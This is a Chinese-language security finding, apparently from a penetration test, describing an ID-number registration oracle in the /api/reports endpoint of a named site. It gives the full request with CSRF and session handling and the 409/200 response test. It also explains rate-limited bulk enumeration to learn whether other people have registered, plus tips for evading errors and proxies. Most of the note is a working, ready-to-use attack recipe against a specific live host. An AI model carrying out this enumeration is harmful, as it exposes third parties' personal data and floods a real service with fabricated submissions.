# 报备接口的身份证「已登记」oracle

## 请求
```
POST /api/reports HTTP/2
Host: wap.redboat.me
Content-Type: application/json
X-XSRF-TOKEN: <从 XSRF-TOKEN cookie 解出的明文>
Cookie: XSRF-TOKEN=...; laravel_session=...

{"request_key":"<uuid4>","name":"测试己","identity_number":"110101199001011237",
 "phone":"13000000599","province":"北京市","city":"北京市","district":"东城区",
 "projects":["金砖"],"other_project":null,"team_count":"0","consent":true}
```

## 判据（同一批次只改 identity_number，其余字段全不同）
| identity_number | 状态 | 含义 |
|---|---|---|
| 已被占用（基线里提交过） | **409** | 该身份证已报备 |
| 全新号码 | **200** | 未报备，且报备成功 |

`b9_dedup_same_id_diff_all` → 409、`b9_fresh_id` → 200，
name/phone 全改也不影响结论 ⇒ 判定键就是 identity_number 本身。

## 为什么值钱
- 每次请求消耗 1/8 的限速配额（响应头 `X-RateLimit-Limit: 8`），可按 8 QPS 匀速枚举；
- 号码不需要有效校验位也能拿到 409/200 的区分（见 batch4 组），
  即「某人是否参与过本项目」可当布尔问句批量问；
- 与 3657（校验位可自造）不同：这条泄露的是**他人的登记状态**。

## 失败常见原因
- 不带 `X-XSRF-TOKEN` → 419（CSRF 页）；先 GET / 取 cookie 再 urldecode+base64 解 value；
- 并发过高 → 429，remaining 归零即停；
- 走代理 → TLS 000 假阴性，必须 `--noproxy '*'`。